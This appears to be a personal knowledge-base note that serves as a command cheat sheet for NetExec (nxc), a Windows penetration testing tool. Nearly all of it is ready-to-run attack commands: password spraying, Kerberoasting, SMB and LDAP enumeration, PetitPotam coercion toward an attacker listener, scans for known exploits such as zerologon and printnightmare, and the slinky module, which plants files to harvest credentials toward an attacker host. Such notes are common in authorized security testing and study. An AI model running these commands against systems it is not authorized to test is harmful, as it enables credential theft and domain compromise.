---
tags:
  - security
  - windows
aliases:
  - nxc
---
A tool to execute any code remotely from the internet
# Installation
- https://www.netexec.wiki/
# Usage
### Password Spray
```
nxc smb ips.txt -u usernames.txt -p 'p@ssword'
```
### Read LDAP
```
nxc ldap $DC -u $USER -p $PASSWORD
```
### Read SMB Data
```
nxc smb $DC -u $USER -p $PASSWORD
```
### Enumerate SMB Shares
```
nxc smb scope_ips.txt -u $USER -p $PASSWORD --shares
```
### Read MSSQL Data
```
nxc mssql $DATABASE -u $USER -p $USERPASS
```
### Finding all Coersion Vectors
```
nxc smb $IP -M coerce_plus
```
### Exploiting [[PetitPotam]]
```
nxc smb $IP -M coerce_plus -o METHOD=PetitPotam LISTENER=$KALIIP
```
### Kerberoasting
```
nxc ldap $DCIP -u $USER -p $USERPASS --kerberoasting kerberos_out.txt
```
### Checking [[Endpoint Detection and Response|EDR]]
```
nxc smb $IP -u $USER -p $USERPASS -M enum_av
```
### Checking [[Machine Account Quota|MAQ]]
```
nxc ldap $DCIP -u $USER -p $USERPASS -M maq
```
### Checking CVEs
```
nxc smb $IP -u $USER -p $USERPASS -M zerologon -M printnightmare -M nopac -M smbghost -M ntlmv1 -M remove-mic
```
### Slinky
```
nxc smb $IP -u $USER -p $USERPASS -M slinky -o SERVER=$KALIIP NAME=testfile